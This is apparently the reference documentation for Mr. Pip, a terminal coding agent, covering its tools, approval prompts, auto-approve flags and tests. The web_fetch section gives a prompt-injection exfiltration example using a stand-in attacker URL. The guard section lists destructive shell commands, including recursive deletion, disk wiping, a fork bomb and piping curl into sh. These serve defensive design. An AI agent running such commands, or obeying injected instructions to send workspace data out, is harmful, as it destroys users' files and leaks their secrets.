# Mr. Pip reference

The in-depth docs: setup, configuration, each tool's exact behavior and safety boundary, session logs, and how things were verified. For the overview, see the [README](../README.md).

## Development status

A working terminal coding agent. Inference is configured by **wire protocol, not
provider** ([#34](https://github.com/brombaut/mr-pip/issues/34)): OpenAI Responses or
Anthropic Messages. **`read_file`, recursive `list_files`, `code_search` (ripgrep),
and approval-gated `bash`, `edit_file` and `web_fetch` are on by default** on the
Responses protocol, on Linux (kernel 5.6+). `--no-tools`, or `api = anthropic`,
makes chat text-only.
Every session is saved and can be resumed (see Saved sessions below).

### Build and verify

1. Install the prerequisites:
   - The stable [Rust toolchain](https://rustup.rs/), with edition 2024 support.
   - Linux or macOS for chat (the signal handler uses Unix APIs). Tools need
     Linux, kernel 5.6+ (openat2); elsewhere pass `--no-tools`.
   - [ripgrep](https://github.com/BurntSushi/ripgrep) (`rg`) on `PATH` for
     `code_search`, and `bash` for the `bash` tool.
   - Python 3 for the smoke scripts in `scripts/` only.
2. Run the offline test suite (no API key required):
   ```sh
   cargo test --locked
   ```
3. Install the binary into `~/.cargo/bin` (make sure that's on your `PATH`). It
   doesn't need the repo afterwards:
   ```sh
   cargo install --locked --path .
   ```
4. Create `~/.mrpip/config`. It holds your API key, so mrpip refuses to start if
   other users can read or write it (like ssh):
   ```sh
   mkdir -m 700 -p ~/.mrpip
   install -m 600 /dev/null ~/.mrpip/config
   $EDITOR ~/.mrpip/config
   ```
   ```toml
   # ~/.mrpip/config: `key = value` lines, `#` comments, quotes optional
   base_url = "https://api.openai.com/v1"
   api_key = "sk-..."
   model = "gpt-5"
   # api = "anthropic"   # default: responses (OpenAI Responses API)
   # max_tokens = 8192    # default: 4096
   # context_window = 128000  # optional; set to your model's actual context window
   # sessions = off       # default: on (see "Saved sessions")
   # web_search = local   # default: off (see "`web_search`")
   ```
   `base_url`, `api_key` and `model` are required; a missing or blank one is named
   in a clear error with a nonzero exit. To use the local OpenCode router, set
   `base_url = "http://127.0.0.1:8787/v1"` and `model = "auto"`.
5. Run `mrpip` from any directory.

Each setting can also come from an env var, which wins over the file:
`MRPIP_API`, `MRPIP_BASE_URL`, `MRPIP_API_KEY`, `MRPIP_MODEL`, `MRPIP_MAX_TOKENS`,
`MRPIP_SESSIONS`, `MRPIP_CONTEXT_WINDOW`, `MRPIP_WEB_SEARCH`.
A blank env var is ignored. The key is sent only to `base_url` (never to
redirects), which must be HTTP(S) without embedded credentials, query, or
fragment. `.env` files are ignored by Git but are **not** loaded by the
application. During development, `cargo run --locked -- <flags>` runs the same
binary from the checkout.

`context_window` is an optional positive decimal token count used by `/usage`
and the terminal status bar to show context fullness. It does not change the
provider's limit, reserve tokens, or trigger automatic compaction; use `/compact`
to summarize history when needed.

The Responses client replays native output (including reasoning metadata) without
duplicating displayed text, and rejects unsupported tool calls. Native history is
bound to that client; it is not portable across protocols. Inference can consume
your provider quota.

### Flags and settings (#72)

```
mrpip [--no-tools] [--purr | --dangerously-purr] [--resume ID] [--verbose]
```

The rule for which a choice is:

- A **flag** is a choice for this run: `--no-tools`, `--purr`,
  `--dangerously-purr`, `--resume`, `--verbose`. Flags are never saved.
  Anything that skips a question (`--purr`, `--dangerously-purr`) is only
  ever a flag: it is never read from the environment,
  the config file or a saved session, so that authority is always granted for
  one run by the person starting it.
- A **setting** is a durable preference: `api`, `base_url`, `api_key`,
  `model` (and `model.<role>`), `max_tokens`, `sessions`, `context_window`,
  `web_search`. Settings
  come from `MRPIP_*` environment variables, then `~/.mrpip/config`.
- The **workspace** is neither: it is the directory mrpip is started in.

A flag's value may be written `--flag VALUE` or `--flag=VALUE`. `--help`/`-h`
and `--version`/`-V` are recognised anywhere on the command line (help first).
Giving a flag twice is an error that names the flag. Flags are checked before
settings are loaded, so a bad command line fails without needing credentials.

Removed in #72, each with an error that says so: `--tools` (tools are on by
default), `--workspace PATH` (`cd PATH` first) and `--auto-web-fetch` (web
fetches ask first unless `--purr` or `--dangerously-purr` is given).

### Tools and the workspace

```sh
mrpip                                     # tools on, workspace = current directory
cd /path/to/project && mrpip              # another workspace
mrpip --no-tools                          # text-only chat
```

Tools are on by default with the Responses protocol (the default
`api = responses`); with `api = anthropic`, chat is text-only. The workspace
is the **startup working directory**. It is pinned before settings are
loaded. Starting mrpip in a directory gives the model read access to it (and
approval-gated `bash`/`edit_file`), so start it where you mean to work.

**Selected workspace data is sent to the remote inference provider:** successful
file reads and directory listings enter tool results and subsequent requests.
Choose a workspace whose contents you authorize sending, including hidden files
such as `.env`, credentials, or keys. Reads need no per-call confirmation.
The directory is a file-tool path boundary, **not a shell sandbox**.

**Project instructions (#57):** with tools on, startup reads `AGENTS.md` (or
`CLAUDE.md` if a directory has none) from the workspace and each parent up to
the git root, plus `~/.mrpip/AGENTS.md` for rules across all projects, and adds
them to the system prompt, nearest first, 32 KiB in total. Symlinked files and
directories are skipped. They are read once, so restart after editing them.

### Memory: `remember` and `/memory` (#60)

There is no separate memory store: memory is the instruction files above. The
`remember(note, scope)` tool appends a dated line under a `## Notes` heading
(added if missing):

| Scope | File |
|---|---|
| `project` | `AGENTS.md` at the git root, or `CLAUDE.md` if that is the one the repo uses. Created as `AGENTS.md` if neither exists. Commit it like any other change. |
| `user` | `~/.mrpip/AGENTS.md`, loaded in every project. |

- **Always asks**, even with `--purr` or `--dangerously-purr`. The prompt names
  the scope and the file, so a note headed for the wrong place can be refused.
- It can only append. To fix or remove a note, edit the file.
- A saved note is loaded from the file from the next session on.
- `/memory` lists each loaded instruction file with its path, scope and
  contents, read fresh from disk.

### The crew: `delegate` (#76)

Mr. Pip is the orchestrator: he talks to you and holds the plan. The `delegate`
tool hands a task to one of four crew members, who works in a context of their
own and sends back a report. What they read on the way never enters Mr. Pip's
context; only the report does.

| Name | Job | Starts with | Tools | Project instructions |
|---|---|---|---|---|
| `socks` | scout | a brief | `read_file`, `list_files`, `code_search`, `web_fetch` (and `web_search` when `local`) | yes |
| `mittens` | worker | a brief | the scout's, plus `bash` and `edit_file` | yes |
| `garfield` | critic | only the plan, spec or diff sent to it | same as `socks` | no |
| `cheshire` | advisor | a question and the conversation as a plain-text transcript | none | yes |

- **A brief** for `socks` or `mittens` has four fields, `goal`, `context`,
  `done` and `report`. If any is empty the call is refused and nobody runs.
- **Models:** each role uses `model` unless `model.socks`, `model.mittens`,
  `model.garfield` or `model.cheshire` is set (env: `MRPIP_MODEL_SOCKS`, ...).
  `model.summarize` does the same for `/compact`.
- **Rules in code:** a crew member cannot delegate. It gets at most 40 requests
  per delegation, then stops with "ran out of turns". Delegations run one at a
  time, so there is never more than one writer. Approvals, `--purr`, workspace
  checks and Esc/Ctrl-C work for the crew as for Mr. Pip. Nobody on the crew
  has `remember`.
- **A failure** (an API error, out of turns) comes back to Mr. Pip as a plain
  error. Nothing is retried.
- **On screen** the crew member's tool lines are nested under the delegation
  and named, e.g. `socks: read_file path="src/main.rs"`. An approval prompt
  for a crew member's action appears right under its tool line.
- **In the session log** every event line has an `agent` field (`mrpip` or the
  crew member's name), and each delegation ends with a `transcript` line
  holding that crew member's whole history. `/usage` totals include the crew;
  the context gauge counts Mr. Pip's own requests only.
- The role prompts are `prompts/crew/<name>.md`, compiled in like the others.

### `web_fetch` (#59)

`web_fetch(url)` reads one web page so the model can check current docs, release
notes and versions instead of guessing. It's a plain GET from your machine: no
search service, separate API key or search quota. It is available with tools
on the Responses protocol; Anthropic chat remains text-only. It does not
search: the model must know the URL, or find it with `web_search` (below).

- **Asks first**, like `bash`: the exact URL is shown and fetched only on `y`.
  It only reads, but a URL can carry data out (a prompt-injected page could ask
  the model to fetch `https://attacker/?q=<workspace content>`), so approval is
  the boundary. Approved fetches can reach any host your machine can, including
  `localhost` and private networks.
- Only `http`/`https`. Redirects are followed (the final URL is returned). 30 s
  timeout, at most 2 MiB downloaded and 32 KiB of text returned (truncation is
  reported).
- HTML becomes Markdown via `htmd` (html5ever): headings, lists, code blocks
  and inline `[text](url)` links kept, so the model can follow links and a
  truncated page keeps its URLs; `<head>`, scripts, styles and footers dropped.
  Text, JSON and XML are returned as-is; anything else is refused. A non-2xx status is a `failed` result that still carries the body.
- Shows as `tool: web_fetch url="…"` then `result: ok (N bytes)` or
  `result: failed (status=404)`. The page text appears only with `--verbose`,
  and is in the session log like other tool results.

### `--purr` and `--dangerously-purr` (#68, #69)

By default every approval is asked. Two flags answer approvals for you, for
one run; give one or the other, not both:

| Flag | `web_fetch` | `edit_file` | `bash` |
|------|-------------|-------------|--------|
| (none, the default) | ask | ask | ask |
| `--purr` | approved unasked | approved unasked | approved unasked, unless the guard flags the command; then it asks |
| `--dangerously-purr` | approved unasked | approved unasked | approved unasked, always |

- Opt-in per run: never read from config or the environment and never saved.
  A resumed session does not get the flag back; pass it again. Both flags
  need tools (`--no-tools` is an error). With `api = anthropic` there are no
  tools, so they have no effect.
- Each action is still shown, under
  `auto-approved (--purr):` or `auto-approved (--dangerously-purr):`
  instead of `confirm:`, with the same command text or diff and no question.
  Workspace path checks, limits and timeouts are unchanged: only the question
  is skipped.
- When the guard flags a command, `--purr asks first: <reason>` is
  printed above the usual `confirm:` prompt. Only `y` or `yes` runs it; any
  other answer leaves it unexecuted, as without the flag.
- Keys typed while a turn runs are kept for the next message, except when the
  guard asks: then they are discarded, as for any approval prompt. Esc still
  cancels the turn and Ctrl-C still exits.
- The banner and `/tools` show the flag. The session log's `session_start`
  (and `resume`) settings carry `"approve"`: `"ask"`, `"guarded"` (`--purr`)
  or `"all"` (`--dangerously-purr`). Every `approval` line has `"by"`:
  `"user"`, `"--purr"` or `"--dangerously-purr"`.

**`--purr` is a guardrail, not a sandbox and not a promise of safety.** The
guard is a short denylist. It cannot see what a script, a build tool
(`make`, `npm run`), or an interpreter (`python -c`, `perl -e`) does, and it
does not catch every destructive program or an obfuscated command. File edits
and network access are not checked. Any file or page the model reads can
steer it (prompt injection).

**`--dangerously-purr` checks nothing.** `bash` is not sandboxed, so the model
can run any command, reach outside the workspace, change or delete any file
you can, and reach the network. Use it only where a mistake is cheap to undo:
a container or a throwaway VM.

#### What the `--purr` guard asks about

The rules live in `src/guard.rs` (`ALWAYS` and `rule`). A command is asked
about when any command inside it matches:

- **Deletion:** `rm` with a recursive flag (`-r`, `-R`, `-rf`, `-fr`, split
  flags, `--recursive` and its abbreviations, `--no-preserve-root`), with or
  without `-f`; `find … -delete`; `shred`. Plain `rm file` and `rm -f file`
  run unasked.
- **Disks and devices:** `mkfs*`, `mkswap`, `wipefs`, `blkdiscard`, `fdisk`,
  `sfdisk`, `cfdisk`, `gdisk`, `sgdisk`, `parted`; `dd` with `of=` a `/dev`
  device or a computed target; output redirected to a `/dev` path other than
  the pseudo-files (`/dev/null`, `/dev/stdout`, `/dev/stderr`, `/dev/tty`,
  `/dev/fd/…`, …).
- **Git:** `git reset --hard`; `git clean` with `-f`/`--force` (not with
  `-n`); `git push` with `-f`, `--force…`, `--mirror` or a `+refspec`.
- **Permissions:** recursive `chmod`, `chown` or `chgrp` naming `/`, `~`,
  `$HOME`, `/home/<user>`, or a path under a system directory (`/etc`,
  `/usr`, `/var`, …).
- **Power:** `shutdown`, `reboot`, `halt`, `poweroff`, `init 0`/`6`,
  `systemctl poweroff|reboot|halt|kexec|suspend|hibernate`.
- **Fork bombs:** a shell function that pipes into itself (`:(){ :|:& };:`).

How commands are found:

- The command text is split the way a shell would: quotes, escapes, comments
  and heredoc bodies are respected, so `echo 'rm -rf x'` is just text. Every
  command is checked: each side of `;`, `&&`, `||`, `|` and `&`, subshells and
  groups, `if`/`for`/`while`/`case` bodies, and `$(…)`, backtick and `<(…)`
  substitutions, including inside double quotes.
- The program is matched by its base name, so `/bin/rm` and `\rm` are `rm`.
- Wrappers are looked through: `sudo`, `doas`, `env`, `command`, `exec`,
  `builtin`, `nohup`, `time`, `nice`, `ionice`, `timeout`, `stdbuf`,
  `setsid`, `watch`, `busybox`, `xargs`, and `find -exec`.
- Nested shells are analysed: the script given to `sh`/`bash`/`dash`/`zsh`/
  `ksh`/`fish` `-c`, and the text given to `eval`.

It also asks when it cannot analyse the command with confidence:

- an unfinished quote or substitution, or very deep nesting;
- a program name that is computed (`$CMD …`, `$(which rm) …`) or contains a
  glob, also behind a wrapper (`sudo $CMD`);
- `bash -c`/`eval` given computed text;
- a shell that reads its commands from input (`curl … | sh`, `bash <<EOF`);
- an unquoted heredoc whose body runs a command substitution.

A script file (`bash build.sh`, `./run.sh`) runs unasked: its contents are not
read.

### Streamed replies (#62)

Reply text is shown while the model writes it, not after the request ends.

- The Responses client sends `"stream": true` and reads server-sent events.
  `response.output_text.delta` events are passed on for display; the reply
  itself is the full response inside the final `response.completed` (or
  `response.incomplete`) event, validated exactly as before.
- Tool calls never stream. They are read only from the completed response, so
  a call is never shown as text, parsed or run in pieces.
- Text is printed a paragraph at a time, each once the blank line after it
  arrives. A table or code fence is complete by then, so nothing is redrawn
  and the output is byte-for-byte what a non-streamed reply prints. Piped
  output streams the same way, in the same `Assistant:` format.
- Deltas are display only: not logged, not kept in history. Esc or Ctrl-C
  mid-reply drops the request as before; text already printed stays on screen.
- A stream that ends early, or carries `response.failed` or `error`, is an
  error for that turn and nothing from it is run or kept.
- A server that ignores `stream` and answers with plain JSON still works; the
  reply then appears all at once. The Anthropic client does not stream.
- Only a reply's first text part streams; any further part appears when the
  response completes.

### `web_search` (#54, #59)

`web_search` (or `MRPIP_WEB_SEARCH`) is `off` (default), `local` or `hosted`.
Either way it needs tools on (it follows `--no-tools` and `api = anthropic`),
needs no approval since it only reads, and **queries leave your machine**: the
model writes them, possibly from workspace content.

- **`local`** adds mrpip's own `web_search(query)` tool, so it works with any
  model on any provider. The query goes to [Exa](https://exa.ai)'s public
  endpoint (`https://mcp.exa.ai/mcp`), which needs no API key. The model gets
  the top 5 results (title, URL, excerpt), capped at 16 KiB, with a 30 s
  timeout, and can read a full page with `web_fetch`.
- **`hosted`** declares the provider's hosted `web_search` tool instead. The
  provider runs the search; mrpip only replays the `web_search_call` items it
  returns. Only some Responses servers run it. OpenAI's does; a server without
  it may return an HTTP error, or may drop the tool silently (the OpenCode
  router does), so the model answers without searching.

Each search shows as `tool: web_search query="…"` and `result: ok` (or an
error), counts in `/tools` and is logged like other tool calls.

### `bash` and the approval prompt (#14, #15)

Before **every** `bash` call the exact command is shown on stderr:

```text
confirm:
  | bash in /path/to/workspace:
  | cargo test
approve the 2-line, 38-byte request above? [y/N]
```

Every line is marked with `  | ` and the answer line gives the exact size, so a
payload can't hide behind a run of blank lines or padding. Tabs, control
characters and invisible or direction-changing Unicode (zero-width and bidi
controls) are shown as `�` (U+FFFD), and the prompt says so (#36).

Only `y` or `yes` typed after the prompt appears runs it. Anything else denies it.
EOF or an input error also means unavailable. The model gets a recoverable
`rejected` result and nothing runs. Lines typed before the prompt appeared are
discarded and reported, so type-ahead can never approve a command. Ctrl-C at the
prompt runs nothing, and a prompt the tool stopped waiting on can't be answered.

An approved command runs as `bash -c` in the workspace with stdin closed and
`MRPIP_API_KEY` removed from its environment, in its
own process group, with a 300-second timeout. stdout and stderr are each capped at
32768 bytes, and truncation is reported. The model gets `exit_code`, `signal`,
`stdout` and `stderr` separately: exit 0 is `success`, anything else is `failed`
(a missing exit code is never reported as 0). On timeout or Ctrl-C the whole
process group is killed and reaped, and the result is `interrupted` with
`side_effects_uncertain=true`. After a normal exit, leftover background jobs in
the group are killed too, so `cmd &` daemons don't survive the call. A descendant
that leaves the group (`setsid`) can escape; its pipes are abandoned after 2 seconds.

**The workspace is the command's working directory, not a sandbox.** An approved
command can read or change any path your user can, and reach the network. Review
each command.

### `edit_file` (#16)

`edit_file(path, old_str, new_str)` replaces `old_str` only when it occurs
**exactly once** in a UTF-8 file of up to 1 MiB. Zero or multiple matches, or
identical strings, are errors and change nothing. An empty `old_str` creates a
missing file only. It never overwrites an existing one, and the parent directory
must already exist. Paths use the same pinned, symlink-free workspace rules as
`read_file`.

The checks run before you're asked, so you only approve edits that will apply.
The prompt shows the path and a line diff of the exact old and new text: every
old line once as `  ` (unchanged) or `- `, every new line once as `  ` or `+ `.
A new file shows all its lines as `+ `. On a color terminal, `-` lines are red and
`+` lines green. After approval:
- If the file changed while the prompt was open, nothing is written.
- An edit is written to a temp file next to the target, keeps the original
  permissions, and is swapped in with one `rename`. That's the only mutation, so
  the file is never half written. Other hard links keep the old content.
- A create uses exclusive create, so a file or symlink that appeared meanwhile is
  never clobbered.

Denial, EOF and Ctrl-C at the prompt change nothing. A writer racing between the
final check and the rename can still be lost. Editors that write without locking
can't be fully excluded.

### `code_search` (#18)

`code_search(pattern, path?, file_type?, case_sensitive?)` runs ripgrep (`rg`,
which must be on `PATH`) over the workspace and returns `path:line:text` lines,
with paths relative to the workspace. It's read-only and isn't confirmed, like
`read_file`. It's case-sensitive unless `case_sensitive` is `false`, and
`file_type` is an rg type such as `rust` or `py`.
- There's no shell. Each input is its own argument, and the pattern is passed as
  `--regexp=…`, so a pattern can't become a flag. `--no-config` ignores
  `RIPGREP_CONFIG_PATH`.
- rg's working directory is the pinned workspace descriptor. A `path` goes
  through the same symlink-free checks as `read_file`. rg's own walk skips
  hidden, `.gitignore`d and binary files and never follows symlinks.
- Lines are cut at 500 columns. Output is capped at 32 KiB of whole lines, with
  `truncated` set when it hits the cap. The search times out after 30 seconds.
- No matches is a success with `match_count: 0`. A bad regex, an unknown type or
  a missing path is a recoverable error that includes rg's message.

Tool activity is always visible on **stderr**: one `tool:` line per requested call,
followed by a `result:` or `error:` line. The `tool:` line shows the call's
inputs (#70), JSON-quoted with terminal controls neutralized:

| Tool | Shown |
|------|-------|
| `read_file`, `list_files`, `edit_file` | `path` |
| `code_search` | `pattern`, and `path`, `file_type`, `case_sensitive` when given |
| `bash` | `command` |
| `web_fetch` | `url` |
| `web_search` | `query` |

For example: `tool: bash command="cargo test --lib guard"`. A value longer than
300 characters is cut with `…`. `edit_file`'s old and new text are not shown
here (the approval prompt shows them as a diff), and an unrecognized tool shows
as `tool: [unrecognized tool] inputs=[redacted]`.

Likely credentials in a shown value are replaced with `[redacted]`:

- the value after a name ending in `key`, `token`, `secret`, `password`,
  `passwd` or `credentials` (`MRPIP_API_KEY=…`, `GITHUB_TOKEN=…`, `apiKey: …`,
  `"password": "…"`, `?api_key=…`, `--password …`), which covers `.env`-style
  lines. A bare `key` (`sort --key=2`) is left alone, and so is a value that is a
  variable or placeholder (`$TOKEN`, `<token>`);
- `Authorization`, `Proxy-Authorization`, `Cookie` and `Set-Cookie` header
  values (the `Bearer`/`Basic` scheme word is kept);
- tokens with a well-known prefix (`sk-`, `ghp_` and the other GitHub prefixes,
  `github_pat_`, `glpat-`, `xox?-`, `AKIA`, `ASIA`, `AIza`, `npm_`, `hf_`, and
  JWTs starting `eyJ`) that are at least 20 characters and contain a digit;
- `-----BEGIN … PRIVATE KEY-----` blocks, and the password in
  `scheme://user:password@host`.

**This is best-effort privacy filtering, not a security boundary.** It guesses
from names and shapes, so a secret with an ordinary name, an unknown format, a
`curl -u user:pass`, or one assembled inside a shell command is shown, and an
ordinary value with a secret-sounding name is hidden. It changes the `tool:`
line only: the tool runs with its real input, the approval prompt shows the
exact command or diff unredacted (you are approving it), and the session log
and `--verbose` output hold the raw inputs. The rules are in `src/redact.rs`.

Success shows a byte or entry count, never file contents or listing entries.
Failures/rejections show status with details withheld;
interruptions distinguish not-executed calls and report uncertain side effects,
without printing partial output or free-form reasons. This is
**not complete auditing, secret detection, or
approval**: paths, URLs and commands themselves may be sensitive, and ordinary assistant
text may quote private data. Intermediate assistant text appears on stdout before
tool dispatch; the final reply follows as
usual. Raw tool inputs/results and native metadata are not dumped to the terminal.

To live-test the actual binary safely, using only a fresh synthetic fixture:

```sh
cargo build --locked
python3 scripts/smoke_read_file.py --live
```

The harness uses your configured settings, runs the binary from a disposable directory
(which is therefore the workspace), and removes it afterward. A random marker
appears **only in the fixture, never in the prompt**; exact first-turn return
therefore requires reading it and continuing inference with the native tool result.
A second turn verifies recall. It fails on wrong/extra/missing replies, unexpected
stderr (only exact synthetic path/byte-count events are allowed), nonzero exit,
or a 180-second timeout; captured provider diagnostics are never
printed. Real requests consume provider quota. Initially verified on 2026-10-30
with the actual binary built from `40d9847`. Repeated at `95f5704` after the #32
display change: file-only marker return through native tool continuation,
second-turn recall, exact path/byte-count-only diagnostics, and clean EOF all passed.
Native call-ID pairing and reasoning replay are additionally inspected in mocked wire requests;
this smoke deliberately does not log live credentials, prompts, or native metadata.

### Chat behavior

- Type a message at `You:` and press Enter; replies appear as `Assistant:` text in both inference modes
  (on a terminal, the prompt is `>` and replies get an orange `●` gutter instead, see below).
  Blank lines are ignored. Piped input is one line per turn; on a terminal a message can span lines (below).
- On a terminal (stdin, stdout and stderr all TTYs), mrpip opens with Pip, the
  orange tabby, next to the version, model, workspace and session id. While a
  request or tool runs, a spinner on stderr shows what's happening and the elapsed
  time. Messages are separated by blank lines; each reply starts with an orange
  `●` and its lines are indented beside it, and tool lines hang dim under the turn
  (`⎿`), with only the keywords colored: the tool name in Pip's orange, `ok` tan,
  `failed`/`error` red, `rejected`/`interrupted`/`cancelled` pink (#64). `/help` lists
  its command names in the same orange. Each turn ends with a dim caption: tokens in, tokens out and time. The prompt
  sits between two dim rules, like an input box, and long input wraps inside it
  (the bottom rule and bar move down); after Enter only the plain
  `> message` line stays. A dim two-line status bar sits under the input box, the
  spinner and approval questions: model, workspace (or `tools off`) and session
  id on the first line; the session's tokens and, with `context_window` set, how
  full the context is on the second, plus a hint for the keys that work right now. It's redrawn in place (and on resize) rather than printed, so
  scrollback only holds the conversation (#53). `NO_COLOR` (or `TERM=dumb`)
  drops the colors and swaps Pip for ASCII art. When any stream is piped, output
  is the plain text shown above, with no banner, spinner or footer (#39). The
  approval prompt is only styled by tinting edit diff lines red and green.
- On a terminal the input line is editable: Left/Right (Ctrl-B/F), Home/End
  (Ctrl-A/E), Backspace/Delete, Ctrl-U to clear, Up/Down (Ctrl-P/N) for this
  session's earlier messages. A newline inside a message: Shift+Enter where the
  terminal reports it (mrpip asks for xterm modifyOtherKeys; inside tmux that
  needs `extended-keys on`), Alt+Enter, or `\` then Enter, which works anywhere.
  Keys typed while a turn runs fill the next message
  and appear at its prompt; they can never answer an approval prompt, which
  starts empty. Replies get markdown styling (#66): headings, bullets (nested ones
  keep their indent, with a marker per level), bold, inline code, fenced
  blocks, `>` quotes, `---` rules, `[text](url)` links (shown as underlined
  text followed by the URL, never hidden behind it) and GitHub tables. A table
  is drawn as aligned columns under a bold header (`--:` columns
  right-aligned); one too wide for the terminal becomes a `header: value`
  block per row instead. Anything else (`*emphasis*`, numbered lists, link
  titles, malformed tables or links) is shown as written. Styling needs color:
  with `NO_COLOR`, `TERM=dumb` or piped output, replies are printed exactly as
  the model wrote them, tables included. Reply text is neutralized before it
  is styled, so the only escape sequences are mrpip's own colors. The terminal is in raw mode while mrpip runs
  (Ctrl-C still works) and is restored on exit.
- **Esc** while a turn runs cancels it (#40): the request is aborted and a running
  command is killed, using the same path as Ctrl-C, but mrpip keeps running and
  your message comes back in the input line to edit and resend. The turn is
  dropped from history, unless `bash` or `edit_file` already ran (or may have):
  then it stays, with the unfinished parts marked interrupted, so the model knows
  what changed. Read-only tools don't count. Either way the session log records
  it as a `cancelled` turn. Esc at an approval prompt denies.
- **Slash commands** (#44), typed at `You:`, run locally and are never sent to
  the model:

  | Command | Does |
  |---|---|
  | `/help` | list the commands |
  | `/new` (`/clear`) | start a fresh session with empty history (a new log file when sessions are on) |
  | `/resume [id\|last]` | switch to a saved session, with the same checks as `--resume` |
  | `/sessions` | list the 10 newest saved sessions with their first message (`*` marks the current one) |
  | `/model [id]` | show the model, or switch it from the next request on |
  | `/config` | show the active settings and session id; the key is never among them |
  | `/usage` | this session's turns, requests and tokens in and out (cached and reasoning when the provider reports them), the largest and latest request, a line per model, and tokens from resumed history. No cost: there's no reliable price source |
  | `/tools` | each tool with a one-line description, whether it asks first, its limits and this session's calls (ok, failed, denied, interrupted); or why tools are off |
  | `/compact` | ask the current model to summarize the conversation and replace history with the summary, freeing context |
  | `/exit` (`/quit`) | quit |

  To send a message that starts with `/`, type `//`: one slash is removed. An
  unknown command or wrong arguments shows an error and sends nothing.
- Ctrl-C exits, including during a pending request. EOF (Ctrl-D at an empty
  Unix terminal prompt) also exits. Cancelling locally does not guarantee the
  provider stops processing or billing a request that already reached its server.
- The model is the `model` setting. Both protocols default to 4,096 output tokens; set
  `max_tokens = 8192` (or `MRPIP_MAX_TOKENS=8192`) for an optional per-request override. Values must be
  positive decimal integers fitting `u32`; blank, zero, signed, non-digit, and
  overflowing values fail before chat starts. The provider may impose a lower
  model-specific limit. Anthropic receives `max_tokens`; Responses receives
  `max_output_tokens` (which can include reasoning tokens). Truncated replies
  produce a warning. Higher budgets do not extend either client's 120-second
  request timeout and can increase latency/cost; large non-streaming outputs are
  not validated.
- API failures return to the prompt without automatic retry. Text-only turns enter
  history only after a valid reply. Registry-enabled library turns also retain
  completed call/output rounds if later inference fails; replay sends their results
  without re-executing them. A model call with a new ID is a new action, not deduplicated
  by its arguments. Unsupported or incomplete calls are rejected without execution.
  Ctrl-C signals cancellation and awaits active tool cleanup before exit; it does
  not undo side effects. Unstarted calls receive matched interrupted outcomes.
- All assistant text blocks are displayed, including intermediate tool-call replies.
  Terminal control characters in replies and errors are replaced for safe display;
  tool diagnostics use the path/result-only policy above. Original content,
  structured metadata, and other blocks remain intact in history until you
  use `/compact` or start a new session. There is no automatic compaction, so
  long conversations can eventually exceed the model's limit.
- **`/compact`** (#46) makes one inference request with the current history and
  a summary prompt, using the current model and output budget. A complete,
  nonempty text reply replaces history with a note and the summary; system and
  project instructions stay unchanged. Tool calls are not executed during
  compaction. Empty history, API errors, cancellation, invalid replies and
  truncated summaries leave history unchanged. The request consumes provider
  quota and must still fit the model's context limit, so compact before you hit it.
  With sessions on, the replacement is logged as a `compact` event; earlier
  records remain on disk, but resume uses the replacement history.

The inference clients use the configured Responses or Messages API directly,
set timeouts, refuse redirects, and return typed errors. Offline tests use local
mocks and injected clients to cover HTTP handling, complete chat turns, failures, and cancellation without an API key.
A live two-turn session has been verified on the Responses protocol (OpenCode
router), including recall of prior input and clean EOF exit. The Anthropic protocol has not been
live-tested against a real server.

To repeat that test (Python 3 required; **two real requests consume provider quota**):

```sh
cargo build --locked
python3 scripts/smoke_chat.py --live
```

It runs the real binary with your configured settings (`~/.mrpip/config` and any
`MRPIP_*` overrides). It requires `--live` to acknowledge quota use, uses a fresh
synthetic marker, verifies exact two-turn recall and clean EOF exit, and fails
on stderr output or a 180-second harness timeout. The script never reads
credentials itself or echoes captured binary output, errors, or keys. Live tests are not run by `cargo test` or CI. Run the harness's
offline tests with `python3 -m unittest discover -s scripts -p 'test_*.py'`.

### Tool plumbing

`src/tools.rs` provides schemars schemas, typed input deserialization, duplicate-safe
registration, and sequential async dispatch with call-ID-matched structured outcomes.
Cancellation is cooperative: handlers must observe the signal and finish cleanup;
callers must await finalization rather than drop the dispatch future. Workspace
configuration and a cancellable confirmation interface are provided, not a sandbox
or terminal permission UI. Input structs should deny unknown fields; handlers must
validate semantic constraints.

`Agent::with_tools(ResponsesClient, model, max_tokens, registry, context)` explicitly
connects a nonempty registry to the native loop. `Agent::new` stays text-only;
Anthropic never advertises tools. Calls execute sequentially once, and assistant
calls/results commit together before continuation. Native reasoning and output
ordering survive replay. Malformed arguments, unknown names, denial/unavailable
approval, and handler errors return JSON outcomes inside `function_call_output`,
not success strings. Incomplete/truncated call replies never dispatch.

For library cancellation, call `send_message_with_cancellation` with a fresh token,
cancel that token, and **await the turn**. The token replaces the context's template
token; dropping the turn during tool execution is not safe cancellation. Handlers
must observe cancellation, finalize cleanup, and report partial/uncertain effects.
The terminal follows this contract and reports interruption without claiming rollback.
`send_message_with_events` adds a synchronous observer for intermediate text and
per-call request/outcome events; the final response is still returned normally.
These library events contain private data: consumers must filter before displaying
or storing them. The terminal cancels on event-output failure and awaits tool/history
finalization before returning the IO error.

The binary registers `read_file`, `list_files`, `code_search`, `bash`, `edit_file`, `web_fetch`, `remember` and `delegate` (and `web_search` when it is `local`) unless tools are off (`--no-tools` or `api = anthropic`).
Actual-binary mock tests exercise recursive listings followed by real file reads,
recoverable traversal/missing/non-directory errors, optional listing paths,
exact call-ID pairing, and native reasoning replay in subsequent requests with both
explicit and default workspaces. Actual-agent OpenCode read-only live acceptance
also passed with the disposable-fixture harness above. `tests/bash.rs` drives the
real `bash` tool through the real terminal prompt (approve, deny, type-ahead, EOF,
Ctrl-C at the prompt). It also checks that Ctrl-C on the actual binary, while an
approved command and a backgrounded descendant run with stdin open, exits within
5 seconds and leaves neither alive. A live approved `bash` round trip against the
configured endpoint passed. `tests/edit_file.rs` covers single, zero and
multiple matches, create-only semantics, permission preservation, denial and
cancellation, changes made while the prompt is open, and symlink/traversal escapes.
A live approved edit plus create round trip passed.

### `read_file` boundary

`read_file::register_read_file(registry, workspace)` pins the selected directory
at registration. On Linux (kernel 5.6+), `rustix` exposes `openat2` so each lookup
is resolved beneath that directory with **all symlinks forbidden**, including
symlinks in the workspace path or its ancestors. Unsupported/blocked `openat2`
fails closed; there is no canonicalize-then-open fallback. Only nonempty relative
paths without `.`/`..` segments are accepted. Errors contain no requested or
resolved filenames. No confirmation is required for this read-only capability.

Only regular UTF-8 files up to **65,536 bytes** are returned. Oversized, binary,
missing, or unreadable files produce recoverable errors, never partial content.
The actual read is bounded as well as the metadata check. Linux `O_PATH` pins the
inode without activating devices or blocking on FIFOs; after verifying its type,
the tool reopens that still-live descriptor through trusted `/proc/self/fd`.
Blocking IO runs off the async executor and is awaited on cancellation (kernel IO
on a stalled filesystem is not guaranteed to stop promptly).

